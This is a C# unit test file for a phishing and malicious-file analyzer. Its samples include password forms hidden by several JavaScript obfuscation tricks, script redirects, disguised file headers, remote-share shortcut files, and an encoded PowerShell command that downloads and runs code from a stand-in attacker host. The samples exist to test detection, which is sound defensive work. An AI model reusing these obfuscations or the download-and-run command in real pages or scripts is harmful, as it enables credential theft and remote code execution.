using System.Text;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

/// <summary>Phishing pages arrive as files whose content only appears once a script has decoded it.</summary>
public sealed class HiddenContentTests
{
    private const string Form = "<form action=\"https://collect.phish-test.sbs/p\"><input type=\"password\"></form>";
    private const string Address = "https://collect.phish-test.sbs/login";

    public static TheoryData<string> HiddenForms => new()
    {
        $"document.write(atob(\"{B64(Form)}\"))",
        $"document.write(atob(atob('{B64(B64(Form))}')))",
        $"document.write(unescape('{Uri.EscapeDataString(Form)}'))",
        $"document.write(\"{string.Concat(Form.Select(ch => $"\\x{(int)ch:x2}"))}\")",
        $"document.write(`{string.Concat(Form.Select(ch => $"\\u{(int)ch:x4}"))}`)",
        $"document.write(String.fromCharCode({string.Join(", ", Form.Select(ch => (int)ch))}))",
        $"var frame = 'data:text/html;base64,{B64(Form)}'"
    };

    [Theory]
    [MemberData(nameof(HiddenForms))]
    public void PasswordForm_HiddenInAScript_IsFound(string script)
    {
        var result = Analyze("invoice.html", $"<html><body><script>{script}</script></body></html>");

        Assert.Equal(ThreatVerdict.Malicious, result.Verdict);
        Assert.Contains(result.Findings, f => f.StartsWith("The page hides its password form"));
        Assert.Contains(result.Findings, f => f.Contains("sends what is entered to another site, 'collect.phish-test.sbs'"));
        Assert.Contains(result.CarvedIocs, i => i.Value == "https://collect.phish-test.sbs/p");
    }

    [Theory]
    [InlineData("<html><script>location.href = \"https://collect.phish-test.sbs/login\";</script></html>")]
    [InlineData("<html><script>window.location.replace('https://collect.phish-test.sbs/login')</script></html>")]
    [InlineData("<html><script>var u = atob('aHR0cHM6Ly9jb2xsZWN0LnBoaXNoLXRlc3Quc2JzL2xvZ2lu'); top.location = u;</script></html>")]
    [InlineData("<html><script>eval(atob('bG9jYXRpb24uYXNzaWduKCJodHRwczovL2NvbGxlY3QucGhpc2gtdGVzdC5zYnMvbG9naW4iKQ=='))</script></html>")]
    public void PageThatOnlyRedirectsWithAScript_IsFollowed(string html) =>
        Assert.Equal(Address, PageInspector.Inspect(html, new Uri("https://hacked.example/")).RefreshTarget);

    /// <summary>One element in front decides where all addresses without a site lead.</summary>
    [Fact]
    public void FormBehindABaseAddress_GoesToThatSite()
    {
        const string form = "<!doctype html><title>x</title><base href='https://collect.phish-test.sbs/'>";
        var links = string.Concat(Enumerable.Repeat("<a href='x'>y</a>", 3000));

        Assert.All([form, form + links], start =>
            Assert.Contains(Analyze("a.html", $"{start}<form action='p.php'><input type='password'></form>").Findings, f => f.Contains("to another site, 'collect.phish-test.sbs'")));
    }

    /// <summary>It is a part of every link, so a megabyte of it would become gigabytes.</summary>
    [Fact]
    public void LongBaseAddress_IsNotMultiplied()
    {
        var page = $"<base href='https://a.example/{new string('a', 1_000_000)}/'>{string.Concat(Enumerable.Repeat("<a href='x'>y</a>", 1900))}";
        var before = GC.GetAllocatedBytesForCurrentThread();

        Assert.Contains(Analyze("a.html", $"<!doctype html>{page}").Findings, f => f.Contains("more links") && AnalysisGap.IsIn(f));
        Assert.Contains(Analyze("a.eml", $"From: a@b.example\nTo: c@d.example\nSubject: x\nContent-Type: text/html\n\n{page}").Findings, f => f.Contains("more links") && AnalysisGap.IsIn(f));

        Assert.InRange(GC.GetAllocatedBytesForCurrentThread() - before, 0, 300_000_000);
    }

    [Fact]
    public void ScriptOnAnOrdinaryPage_IsNotTakenForARedirect()
    {
        const string script = "<script>button.onclick = () => { location.href = \"/logout\"; }</script>";

        Assert.Null(PageInspector.Inspect($"<html>{script}<p>{new string('a', 300)}</p></html>", new Uri("https://shop.example/")).RefreshTarget);

        // An application that draws itself with a script shows nothing either
        var application = PageInspector.Inspect($"<html>{script}<script>{new string('a', 20_000)}</script></html>", new Uri("https://shop.example/"));
        Assert.Null(application.RefreshTarget);
        Assert.Contains(application.Findings, f => f.Contains("'/logout'") && f.EndsWith("This was not followed."));
    }

    [Theory]
    [InlineData("<!--{0}-->")]
    [InlineData("<style>{0}</style>")]
    public void PaddingWithoutEffect_DoesNotKeepARedirectFromBeingFollowed(string padding) =>
        Assert.Equal(Address, PageInspector.Inspect(
            $"<html>{padding.Replace("{0}", new string('a', 15_000))}<script>location = '{Address}'; /*{new string('b', 230)}*/</script></html>", new Uri("https://hacked.example/")).RefreshTarget);

    [Fact]
    public void PageThatStealsAndThenLeavesForTheGenuineSite_IsJudgedByWhatItDid()
    {
        var page = PageInspector.Inspect($"<html><title>PayPal login</title>{Form}<script>if (done) location = 'https://www.paypal.com/'</script></html>", new Uri("https://hacked.example/"));

        Assert.Null(page.RefreshTarget);
        Assert.Contains(page.Findings, f => f.Contains("can send its visitor on to 'https://www.paypal.com/'"));

        var genuine = new PageEvidence(0, ["The page asks for a password."], null);
        Assert.Equal(page.Score, PageEvidence.Stronger(page, genuine)!.Score);
        Assert.Equal(page.Findings, PageEvidence.Stronger(page, genuine)!.Findings);
        Assert.Equal(page.Score, PageEvidence.Stronger(genuine, page)!.Score);
    }

    /// <summary>Things in front of or around a phishing page that must not change what it is.</summary>
    public static TheoryData<string, byte[]> Disguises()
    {
        var page = $"<html><title>PayPal login</title>{Form}</html>";
        byte[] Bytes(string text) => Encoding.UTF8.GetBytes(text);
        var signature = new byte[600];
        "<!--"u8.CopyTo(signature);
        "ustar"u8.CopyTo(signature.AsSpan(257));
        return new()
        {
            { "a.html", Bytes($"BEGIN:VCALENDAR\r\n{page}") },
            { "a.html", Bytes($"[InternetShortcut]\r\n{page}") },
            { "a.htm", Bytes($"GIF89a{page}") },
            { "a.html", Bytes($"%PDF-1.7 endobj {page}") },
            { "a.html", Bytes($"From: a@b.example\r\nSubject: x\r\nTo: c\r\nMIME-Version: 1.0\r\n\r\n{page}") },
            { "a.html", Bytes($"<!--:\r\nSnapshot-Content-Location: x\r\nMIME-Version: 1.0\r\nContent-Type: text/html\r\n\r\n<p>Hello</p>\r\n-->{page}") },
            { "a.html", [.. signature.Select(b => b == 0 ? (byte)' ' : b), .. "-->"u8, .. Bytes(page)] },
            { "a.html", [.. signature, .. "-->"u8, .. Bytes(page)] },
            { "a.html", [0xFF, 0xFE, .. Encoding.Unicode.GetBytes(page)] },
            { "a.html", [0xFE, 0xFF, .. Encoding.BigEndianUnicode.GetBytes(page)] },
            { "a.html", Encoding.Unicode.GetBytes(page) },
            { "a.svg", Bytes($"<!--{new string(' ', 9000)}--><s:svg xmlns:s=\"http://www.w3.org/2000/svg\"><s:foreignObject>{page}</s:foreignObject></s:svg>") }
        };
    }

    [Theory]
    [MemberData(nameof(Disguises))]
    public void Disguise_DoesNotChangeWhatAPageIs(string name, byte[] content)
    {
        var result = new StaticArtifactAnalyzer(new IocExtractor()).Analyze(name, content);

        Assert.Equal(ThreatVerdict.Malicious, result.Verdict);
        Assert.Contains(result.CarvedIocs, i => i.Value == "https://collect.phish-test.sbs/p");
    }

    [Theory]
    [InlineData(76, "\n")]
    [InlineData(12, "\r\n   ")]
    [InlineData(20, "\\n")]
    [InlineData(30, "\\\n")]
    [InlineData(25, "\" + \"")]
    public void WrappedBase64_IsReadLikeABrowserReadsIt(int width, string separator)
    {
        var wrapped = string.Join(separator, B64(Form).Chunk(width).Select(line => new string(line)));

        Assert.Equal(ThreatVerdict.Malicious, Analyze("a.html", $"<script>document.write(atob(\"{wrapped}\"))</script>").Verdict);
    }

    [Theory]
    [InlineData("<title>Just a moment...</title><noscript>Enable JavaScript and cookies to continue</noscript><script src=\"/challenge.js\"></script>")]
    [InlineData("<title>Portal</title><div id=root></div><script src=/static/js/main.js></script>")]
    public void PageThatNeedsItsScripts_IsNotCalledBenign(string html)
    {
        var result = Analyze("a.html", $"<html>{html}</html>");

        Assert.Equal(ThreatVerdict.Unknown, result.Verdict);
        Assert.Contains(result.Findings, f => f.StartsWith("The page shows next to nothing without its scripts"));
    }

    [Fact]
    public void RubbishAroundAHiddenPage_DoesNotHideIt()
    {
        var rubbish = B64($"<!--{new string('\u0001', 44)}-->{Form}");

        Assert.Equal(ThreatVerdict.Malicious, Analyze("a.html", $"<script>document.write(atob(\"{rubbish}\"))</script>").Verdict);
    }

    [Fact]
    public void MoreEncodedTextThanIsDecoded_IsNotCalledBenign()
    {
        var padding = B64(B64(new string(' ', 2_000_000)));
        var result = Analyze("a.html", $"<script>x = \"{padding}\"; document.write(atob(atob(atob(\"{B64(B64(B64(Form)))}\"))))</script>");

        Assert.Equal(ThreatVerdict.Unknown, result.Verdict);
        Assert.Contains(result.Findings, AnalysisGap.IsIn);

        // Only the beginning and the end of a very long file are read
        var filler = new string(' ', 3_500_000);
        Assert.All(["", "\0"], start =>
        {
            var padded = Analyze("a.html", $"<html>{start}{filler}{Form}{filler}</html>");
            Assert.Equal(ThreatVerdict.Unknown, padded.Verdict);
            Assert.Contains(padded.Findings, AnalysisGap.IsIn);
        });
    }

    [Fact]
    public void OrdinaryEncodedData_IsNotSuspicious()
    {
        var icon = B64("<svg xmlns=\"http://www.w3.org/2000/svg\" xmlns:inkscape=\"http://www.inkscape.org/namespaces/inkscape\"><path d=\"M0 0h24v24H0z\"/></svg>");
        var picture = Convert.ToBase64String(Enumerable.Range(0, 3000).Select(i => (byte)(i * 7919 >> 3)).ToArray());
        var page = $"<html><title>Sign in</title><style>a{{background:url(data:image/svg+xml;base64,{icon})}}</style><img src=\"data:image/png;base64,{picture}\">" +
                   "<script>window.state = \"\\u003cdiv\\u003e\\u003cinput type=password\\u003e\\u003c/div\\u003e\"; // assets/javascripts/application/components/header</script>" +
                   "<a href=\"/search?q=%D0%BF%D1%80%D0%B8%D0%B2%D0%B5%D1%82\">Our garden opens in March. Bring gloves, seeds and good shoes, and ask for Ana at the gate.</a></html>";

        var result = Analyze("page.html", page);

        Assert.Equal((ThreatVerdict.Benign, 0), (result.Verdict, result.RiskScore));
    }

    [Theory]
    [InlineData("picture.svg", "<?xml version=\"1.0\"?><svg xmlns=\"http://www.w3.org/2000/svg\"><script>location='https://a.sbs/'</script></svg>", "SVG Image", "NL-YARA-021")]
    [InlineData("picture.svg", "<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"go()\"/>", "SVG Image", "NL-YARA-021")]
    [InlineData("Scan.url", "[InternetShortcut]\r\nURL=file://203.0.113.9/share/scan.js\r\n", "Internet Shortcut", "NL-YARA-022")]
    [InlineData("Scan.url", "[InternetShortcut]\r\nURL=https://www.example.org/\r\nIconFile = \\\\203.0.113.9\\i\\a.ico\r\n", "Internet Shortcut", "NL-YARA-022")]
    public void FilesThatLookHarmless_AreFlaggedForWhatTheyDo(string name, string content, string type, string rule)
    {
        var result = Analyze(name, content);

        Assert.Equal(type, result.DetectedFileType);
        Assert.Contains(result.MatchedRules, r => r.RuleId == rule);
        Assert.NotEmpty(AttackTechniqueMapper.Map([], [result]));
    }

    [Theory]
    [InlineData("logo.svg", "<svg xmlns=\"http://www.w3.org/2000/svg\"><title>Logo</title><path d=\"M0 0\"/></svg>")]
    [InlineData("Notes.url", "[InternetShortcut]\r\nURL=file:///C:/Users/Ana/notes.txt\r\n")]
    [InlineData("page.xhtml", "<html xmlns=\"http://www.w3.org/1999/xhtml\"><script src=\"/a.js\"></script><p>Our garden opens in March. Bring gloves, seeds and good shoes, and ask for Ana at the gate.</p><svg xmlns=\"http://www.w3.org/2000/svg\"><path/></svg></html>")]
    [InlineData("page", "<?xml version=\"1.0\"?><html><script>go()</script><p>Our garden opens in March. Bring gloves, seeds and good shoes, and ask for Ana at the gate.</p><svg><path/></svg></html>")]
    [InlineData("Intranet.url", "[InternetShortcut]\r\nURL=https://www.example.org/\r\nIconFile=C:\\Windows\\System32\\url.dll\r\n")]
    public void OrdinaryPicturesAndShortcuts_AreBenign(string name, string content)
    {
        var result = Analyze(name, content);

        Assert.Empty(result.MatchedRules);
        Assert.Equal(ThreatVerdict.Benign, result.Verdict);
    }

    [Fact]
    public void AddressesInCalendarsAndWebArchives_AreComplete()
    {
        var calendar = Analyze("invite.ics", "BEGIN:VCALENDAR\r\nDESCRIPTION:Join https://collect.phish-test.s\r\n bs/login\r\nEND:VCALENDAR\r\n");
        var archive = Analyze("page.mht", $"MIME-Version: 1.0\r\nContent-Type: multipart/related; boundary=\"b\"\r\n\r\n--b\r\nContent-Type: text/html\r\nContent-Transfer-Encoding: base64\r\n\r\n{B64($"<a href=\"{Address}\">Open</a>")}\r\n--b--\r\n");

        Assert.All([calendar, archive], result => Assert.Contains(result.CarvedIocs, i => i.Value == Address));
        Assert.DoesNotContain(archive.Findings, f => f.Contains("hides"));
    }

    [Fact]
    public void EncodedPowerShell_ShowsWhereItDownloadsFrom()
    {
        var command = Convert.ToBase64String(Encoding.Unicode.GetBytes("iex (New-Object Net.WebClient).DownloadString('https://collect.phish-test.sbs/login')"));

        Assert.Contains(Analyze("run.bat", $"@echo off\r\npowershell -nop -enc {command}\r\n").CarvedIocs, i => i.Value == Address);
    }

    [Fact]
    public void HostileEncodings_TakeLittleTime()
    {
        var nested = Form;
        for (var i = 0; i < 12; i++)
        {
            nested = B64(nested);
        }

        string[] files =
        [
            new('A', 4_000_000), B64(new string('<', 3_000_000)), string.Concat(Enumerable.Repeat("%41", 1_300_000)), string.Concat(Enumerable.Repeat("\\x41'", 800_000)),
            string.Concat(Enumerable.Repeat("String.fromCharCode(1,2,3,4,5", 130_000)), $"\"{nested}\"", string.Concat(Enumerable.Repeat("location='", 1500)),
            string.Concat(Enumerable.Repeat("<style>", 500_000)), string.Concat(Enumerable.Repeat("<a style='\\a \\\\'>", 200_000)), $"<img srcset='{new string(',', 3_900_000)}'>"
        ];

        foreach (var file in files)
        {
            var started = Environment.TickCount64;
            var result = Analyze("a.html", $"<html><script>{file}</script></html>");
            Assert.InRange(Environment.TickCount64 - started, 0, 10_000);

            // An error, such as a lack of memory, only ends the step it is in
            Assert.DoesNotContain(result.Findings, f => f.Contains("Exception", StringComparison.Ordinal));
        }
    }

    private static StaticArtifactAnalysisResult Analyze(string name, string content) =>
        new StaticArtifactAnalyzer(new IocExtractor()).Analyze(name, Encoding.UTF8.GetBytes(content));

    private static string B64(string text) => Convert.ToBase64String(Encoding.UTF8.GetBytes(text));
}
